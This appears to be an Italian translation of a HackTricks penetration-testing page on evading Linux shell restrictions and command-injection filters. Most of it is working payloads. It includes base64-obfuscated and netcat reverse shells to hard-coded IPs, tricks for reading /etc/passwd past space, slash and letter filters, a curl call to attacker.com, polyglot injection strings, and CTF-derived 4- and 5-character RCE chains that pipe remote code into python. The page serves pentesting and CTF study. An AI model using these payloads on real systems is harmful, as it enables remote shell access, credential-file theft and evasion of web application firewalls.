# <span class="translation-source-anchor" id="bypass-linux-restrictions"></span>Aggirare le restrizioni di Linux

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="common-limitations-bypasses"></span>Metodi comuni per aggirare le limitazioni

Le raccolte di command injection e di tecniche per eludere i WAF in PayloadsAllTheThings, il cheat sheet di Bo0oM e i due articoli di Secjuice collegati forniscono un contesto sulle variazioni della sintassi della shell in questa sezione.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)</sup>

Per individuare un punto di esecuzione della shell e confermare un'esecuzione blind, consulta [Command Injection](../../../pentesting-web/command-injection.md).

### <span class="translation-source-anchor" id="reverse-shell"></span>Shell inversa

```bash
# Double-Base64 payload
echo "echo $(echo 'bash -i >& /dev/tcp/10.10.14.8/4444 0>&1' | base64 | base64)|ba''se''6''4 -''d|ba''se''64 -''d|b''a''s''h" | sed 's/ /${IFS}/g'
# echo${IFS}WW1GemFDQXRhU0ErSmlBdlpHVjJMM1JqY0M4eE1DNHhNQzR4TkM0NEx6UTBORFFnTUQ0bU1Rbz0K|ba''se''6''4${IFS}-''d|ba''se''64${IFS}-''d|b''a''s''h
```

### <span class="translation-source-anchor" id="short-rev-shell"></span>Shell inversa breve

```bash
#Trick from Dikline
#Get a rev shell with
(sh)0>/dev/tcp/10.10.10.10/443
#Then get the out of the rev shell executing inside of it:
exec >&0
```

### <span class="translation-source-anchor" id="bypass-paths-and-forbidden-words"></span>Percorsi di aggiramento e parole vietate

```bash
# Question mark binary substitution
/usr/bin/p?ng # /usr/bin/ping
nma? -p 80 localhost # /usr/bin/nmap -p 80 localhost

# Wildcard(*) binary substitution
/usr/bin/who*mi # /usr/bin/whoami

# Wildcard + local directory arguments
touch -- -la # -- stops processing options after the --
ls *
echo * #List current files and folders with echo and wildcard

# [chars]
/usr/bin/n[c] # /usr/bin/nc

# Quotes
'p'i'n'g # ping
"w"h"o"a"m"i # whoami
ech''o test # echo test
ech""o test # echo test
bas''e64 # base64

#Backslashes
\u\n\a\m\e \-\a # uname -a
/\b\i\n/////s\h

# $@
who$@ami #whoami

# Transformations (case, reverse, base64)
$(tr "[A-Z]" "[a-z]"<<<"WhOaMi") #whoami -> Upper case to lower case
$(a="WhOaMi";printf %s "${a,,}") #whoami -> transformation (only bash)
$(rev<<<'imaohw') #whoami
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==) #base64

# Execution through $0
echo whoami|$0

# Uninitialized variables: A uninitialized variable equals to null (nothing)
cat$u /etc$u/passwd$u # Use the uninitialized variable without {} before any symbol
p${u}i${u}n${u}g # Equals to ping, use {} to put the uninitialized variables between valid characters

# New lines
p\
i\
n\
g # These 4 lines will equal to ping

# Fake commands
p$(u)i$(u)n$(u)g # Equals to ping but 3 errors trying to execute "u" are shown
w`u`h`u`o`u`a`u`m`u`i # Equals to whoami but 5 errors trying to execute "u" are shown

# Concatenation of strings using history
!-1 # This will be substitute by the last command executed, and !-2 by the penultimate command
mi # This will throw an error
whoa # This will throw an error
!-1!-2 # This will execute whoami
```

### <span class="translation-source-anchor" id="bypass-forbidden-spaces"></span>Aggirare il divieto degli spazi

```bash
# {form}
{cat,lol.txt} # cat lol.txt
{echo,test} # echo test

# IFS - Internal field separator, change " " for any other character ("]" in this case)
cat${IFS}/etc/passwd # cat /etc/passwd
cat$IFS/etc/passwd # cat /etc/passwd

# Put the command line in a variable and then execute it
IFS=];b=wget]10.10.14.21:53/lol]-P]/tmp;$b
IFS=];b=cat]/etc/passwd;$b # Using 2 ";"
IFS=,;`cat<<<cat,/etc/passwd` # Using cat twice
#  Other way, just change each space for ${IFS}
echo${IFS}test

# Using hex format
X=$'cat\x20/etc/passwd'&&$X

# Using tabs
echo "ls\x09-l" | bash

# Undefined variables and !
$u $u # This will be saved in the history and can be used as a space, please notice that the $u variable is undefined
uname!-1\-a # This equals to uname -a
```

### <span class="translation-source-anchor" id="bypass-backslash-and-slash"></span>Aggirare il divieto di backslash e slash

```bash
cat ${HOME:0:1}etc${HOME:0:1}passwd
cat $(echo . | tr '!-0' '"-1')etc$(echo . | tr '!-0' '"-1')passwd
```

### <span class="translation-source-anchor" id="bypass-pipes"></span>Aggirare il divieto delle pipe

```bash
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==)
```

### <span class="translation-source-anchor" id="bypass-with-hex-encoding"></span>Aggirare il divieto con la codifica esadecimale

```bash
echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"
cat `echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"`
abc=$'\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64';cat "$abc"
`echo $'cat\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64'`
cat `xxd -r -p <<< 2f6574632f706173737764`
xxd -r -ps <(echo 2f6574632f706173737764)
cat `xxd -r -ps <(echo 2f6574632f706173737764)`
```

### <span class="translation-source-anchor" id="letter-free-command-names-with-octal-quoting"></span>Nomi di comando senza lettere con quoting ottale

Il quoting ANSI-C di Bash `$'...'` decodifica le sequenze di escape ottali durante la composizione di una parola di comando.<sup>[[7]](#references)</sup>

Una denylist di lettere può quindi risultare inefficace se consente ancora `$`, apici singoli, backslash, cifre e un separatore di comandi. Questo non aggira il filtro se l'input viene passato come argomento dati correttamente quotato.<sup>[[13]](#references)</sup>

In questo test locale, `:` rappresenta il comando precedente e `\151\144` viene decodificato in `id`.<sup>[[7]](#references)</sup> Gli argomenti possono essere codificati come parole separate quando è disponibile un separatore di parole.<sup>[[13]](#references)</sup>

```bash
:;$'\151\144'
```

### <span class="translation-source-anchor" id="bypass-ips"></span>Aggirare i filtri sugli IP

```bash
# Decimal IPs
127.0.0.1 == 2130706433
```

### <span class="translation-source-anchor" id="time-based-data-exfiltration"></span>Esfiltrazione di dati basata sul tempo

```bash
time if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi
```

### <span class="translation-source-anchor" id="getting-chars-from-env-variables"></span>Ottenere caratteri dalle variabili d'ambiente

```bash
echo ${LS_COLORS:10:1} #;
echo ${PATH:0:1} #/
```

### <span class="translation-source-anchor" id="dns-data-exfiltration"></span>Esfiltrazione di dati tramite DNS

Per le callback fuori banda, un servizio simile a Burp Collaborator può indurre un'applicazione bersaglio a interagire con un server esterno; il collegamento [**pingb**](http://pingb.in) esistente viene mantenuto come navigazione storica, non come affermazione sulla disponibilità attuale.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="builtins"></span>Funzioni integrate

In una shell con restrizioni, i builtin disponibili costituiscono la superficie di comando residua per questi esempi; Bash documenta i propri comandi builtin e la sintassi di esecuzione.<sup>[[7]](#references)</sup> Idea tratta da [**devploit**](https://twitter.com/devploit).\
Inizia dalla navigazione esistente [**builtin della shell**](https://www.gnu.org/software/bash/manual/html_node/Shell-Builtin-Commands.html), quindi prova le seguenti tecniche specifiche di Bash:<sup>[[7]](#references)</sup>

```bash
# Get list of builtins
declare builtins

# In these cases PATH won't be set, so you can try to set it
PATH="/bin" /bin/ls
export PATH="/bin"
declare PATH="/bin"
SHELL=/bin/bash

# Hex
$(echo -e "\x2f\x62\x69\x6e\x2f\x6c\x73")
$(echo -e "\x2f\x62\x69\x6e\x2f\x6c\x73")

# Input
read aaa; exec $aaa #Read more commands to execute and execute them
read aaa; eval $aaa

# Get "/" char using printf and env vars
printf %.1s "$PWD"
## Execute /bin/ls
$(printf %.1s "$PWD")bin$(printf %.1s "$PWD")ls
## To get several letters you can use a combination of printf and
declare
declare functions
declare historywords

# Read flag in current dir
source f*
flag.txt:1: command not found: CTF{asdasdasd}

# Read file with read
while read -r line; do echo $line; done < /etc/passwd

# Get env variables
declare

# Get history
history
declare history
declare historywords

# Disable special builtins chars so you can abuse them as scripts
[ #[: ']' expected
## Disable "[" as builtin and enable it as script
enable -n [
echo -e '#!/bin/bash\necho "hello!"' > /tmp/[
chmod +x [
export PATH=/tmp:$PATH
if [ "a" ]; then echo 1; fi # Will print hello!
```

### <span class="translation-source-anchor" id="polyglot-command-injection"></span>Command injection poliglotta

```bash
1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS}
/*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/
```

### <span class="translation-source-anchor" id="bypass-potential-regexes"></span>Regex potenziali da aggirare

```bash
# A regex that only allow letters and numbers might be vulnerable to new line characters
1%0a`curl http://attacker.com`
```

### Bashfuscator

La seguente invocazione usa Bashfuscator, un framework open source per l’offuscamento di Bash; il link al repository nel commento del codice è mantenuto come riferimento di navigazione.<sup>[[8]](#references)</sup>

```bash
# From https://github.com/Bashfuscator/Bashfuscator
./bashfuscator -c 'cat /etc/passwd'
```

### <span class="translation-source-anchor" id="rce-with-5-chars"></span>RCE con 5 caratteri

I seguenti due esempi storici con 5 caratteri sono mantenuti come riproduzioni di challenge: il repository della challenge principale è disponibile presso [il repository di Orange Tsai](https://github.com/orangetw/My-CTF-Web-Challenges), mentre il secondo link all’analisi nel blocco di codice è un riferimento di navigazione, la cui disponibilità attuale non è stata verificata.<sup>[[9]](#references)</sup>

```bash
# From the Orange Tsai BabyFirst Revenge challenge: https://github.com/orangetw/My-CTF-Web-Challenges#babyfirst-revenge
#Orange Tsai solution
## Step 1: generate `ls -t>g` to file "_" to be able to execute ls ordening names by cration date
http://host/?cmd=>ls\
http://host/?cmd=ls>_
http://host/?cmd=>\ \
http://host/?cmd=>-t\
http://host/?cmd=>\>g
http://host/?cmd=ls>>_

## Step2: generate `curl orange.tw|python` to file "g"
## by creating the necesary filenames and writting that content to file "g" executing the previous generated file
http://host/?cmd=>on
http://host/?cmd=>th\
http://host/?cmd=>py\
http://host/?cmd=>\|\
http://host/?cmd=>tw\
http://host/?cmd=>e.\
http://host/?cmd=>ng\
http://host/?cmd=>ra\
http://host/?cmd=>o\
http://host/?cmd=>\ \
http://host/?cmd=>rl\
http://host/?cmd=>cu\
http://host/?cmd=sh _
# Note that a "\" char is added at the end of each filename because "ls" will add a new line between filenames whenwritting to the file

## Finally execute the file "g"
http://host/?cmd=sh g


# Another solution from https://infosec.rm-it.de/2017/11/06/hitcon-2017-ctf-babyfirst-revenge/
# Instead of writing scripts to a file, create an alphabetically ordered the command and execute it with "*"
https://infosec.rm-it.de/2017/11/06/hitcon-2017-ctf-babyfirst-revenge/
## Execute tar command over a folder
http://52.199.204.34/?cmd=>tar
http://52.199.204.34/?cmd=>zcf
http://52.199.204.34/?cmd=>zzz
http://52.199.204.34/?cmd=*%20/h*

# Another curiosity if you can read files of the current folder
ln /f*
## If there is a file /flag.txt that will create a hard link
## to it in the current folder
```

### <span class="translation-source-anchor" id="rce-with-4-chars"></span>RCE con 4 caratteri

```bash
# In a similar fashion to the previous bypass this one just need 4 chars to execute commands
# it will follow the same principle of creating the command `ls -t>g` in a file
# and then generate the full command in filenames
# generate "g> ht- sl" to file "v"
'>dir'
'>sl'
'>g\>'
'>ht-'
'*>v'

# reverse file "v" to file "x", content "ls -th >g"
'>rev'
'*v>x'

# generate "curl orange.tw|python;"
'>\;\\'
'>on\\'
'>th\\'
'>py\\'
'>\|\\'
'>tw\\'
'>e.\\'
'>ng\\'
'>ra\\'
'>o\\'
'>\ \\'
'>rl\\'
'>cu\\'

# got shell
'sh x'
'sh g'
```

## <span class="translation-source-anchor" id="read-onlynoexecdistroless-bypass"></span>Aggirare le protezioni di sola lettura/noexec e le immagini distroless

Se ti trovi all’interno di un filesystem con protezioni di **sola lettura e noexec**, oppure in un’**immagine distroless**, l’ambiente impone vincoli di esecuzione documentati da Linux `mount(8)` e dal progetto Distroless; la pagina collegata raccoglie tecniche per operare entro tali vincoli.<sup>[[11]](#references)[[12]](#references)</sup>

{{#ref}}
bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

## <span class="translation-source-anchor" id="chroot--other-jails-bypass"></span>Aggirare chroot e altre jail

{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

## <span class="translation-source-anchor" id="space-based-bash-nop-sled-bashsledding"></span>NOP sled Bash basato sugli spazi («Bashsledding»)

Quando una vulnerabilità consente di controllare parzialmente un argomento che alla fine raggiunge `system()` o un’altra shell, l’offset del payload può essere incerto. Alan Cao e Will Tan descrivono un caso relativo a un dispositivo embedded con vincoli, in cui un payload di shell è stato distribuito in memoria NVRAM mappata e preceduto da spazi.<sup>[[5]](#references)</sup>

È quindi possibile creare un *NOP sled per Bash* anteponendo al comando effettivo una lunga sequenza di spazi o caratteri di tabulazione; Bash definisce spazi e tabulazioni come caratteri vuoti che separano le parole in un comando semplice.<sup>[[5]](#references)[[7]](#references)</sup>

```bash
# Payload sprayed into an environment variable / NVRAM entry
"                nc -e /bin/sh 10.0.0.1 4444"
# 16× spaces ───┘ ↑ real command
```

Se una catena ROP (o un altro primitivo di corruzione della memoria) passa un puntatore a una stringa di comando che inizia in un punto qualsiasi del blocco di spazi, Bash può analizzare gli spazi iniziali rimanenti fino a raggiungere il comando; nell’exploit del router citato, questo ha permesso di utilizzare offset di stringa incerti.<sup>[[5]](#references)[[7]](#references)</sup>

I casi d’uso pratici su dispositivi embedded con vincoli includono:<sup>[[5]](#references)</sup>

1. **Blob di configurazione mappati in memoria** (ad esempio NVRAM) accessibili da più processi.<sup>[[5]](#references)</sup>
2. Canali di trasmissione del payload in cui l’attaccante non può scrivere byte NULL per allineare il payload (un adattamento generale del problema di allineamento).<sup>[[5]](#references)</sup>
3. Dispositivi embedded con un ambiente BusyBox `ash`/`sh` essenziale, che BusyBox documenta come applet per sistemi con risorse limitate.<sup>[[10]](#references)</sup>

> 🛠️  Combina questa tecnica con gadget ROP che chiamano `system()` in un laboratorio controllato; la ricerca citata sul router dimostra questa combinazione su hardware con risorse limitate.<sup>[[5]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [PayloadsAllTheThings - Iniezione di comandi](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection#exploits)
- [2] [Bo0oM - Elenco di trucchi per aggirare i WAF](https://github.com/Bo0oM/WAF-bypass-Cheat-Sheet)
- [3] [Tecniche di elusione dei firewall per applicazioni web (WAF) n. 2 - theMiddle](https://medium.com/secjuice/web-application-firewall-waf-evasion-techniques-2-125995f3e7b0)
- [4] [Tecniche di elusione del Web Application Firewall (WAF) n. 3 - theMiddle](https://www.secjuice.com/web-application-firewall-waf-evasion/)
- [5] [Alan Cao e Will Tan — Sfruttare vulnerabilità zero-day in hardware abbandonato – blog di Trail of Bits](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [6] [Burp Collaborator - PortSwigger](https://portswigger.net/burp/documentation/desktop/tools/collaborator)
- [7] [bash(1) — pagina del manuale di Linux](https://man7.org/linux/man-pages/man1/bash.1.html)
- [8] [Bashfuscator](https://github.com/Bashfuscator/Bashfuscator)
- [9] [Le mie sfide CTF per il web — Orange Tsai](https://github.com/orangetw/My-CTF-Web-Challenges)
- [10] [BusyBox](https://busybox.net/downloads/BusyBox.html)
- [11] [mount(8) — pagina del manuale di Linux](https://man7.org/linux/man-pages/man8/mount.8.html)
- [12] [Distroless](https://github.com/GoogleContainerTools/distroless)
- [13] [Dojo CTF n. 36: resoconto di Shell Escape — YesWeHack](https://www.yeswehack.com/dojo/dojo-ctf-challenge-winners-36)
{{#include ../../../banners/hacktricks-training.md}}
